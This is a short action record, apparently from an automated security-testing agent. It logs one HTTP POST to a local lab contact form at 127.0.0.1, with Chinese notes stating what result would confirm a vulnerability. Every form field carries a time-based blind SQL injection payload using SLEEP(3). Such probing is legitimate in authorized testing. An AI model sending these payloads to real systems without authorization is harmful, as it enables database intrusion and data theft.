# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~4s, 响应延迟\u003e3s或数据库错误即确认SQLi; 否则记录否定并收口contact表单","directly_call_identifier":"contact_sqli_sleep_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name=x' AND SLEEP(3)-- -\u0026email=x' AND SLEEP(3)-- -\u0026message=x' AND SLEEP(3)-- -","redirect-times":3,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32883/contact.php"},"next_movements":[{"content":"测 contact 表单 SQL 时间盲注 (SLEEP)","id":"contact_injection_test","op":"doing"}]}
```

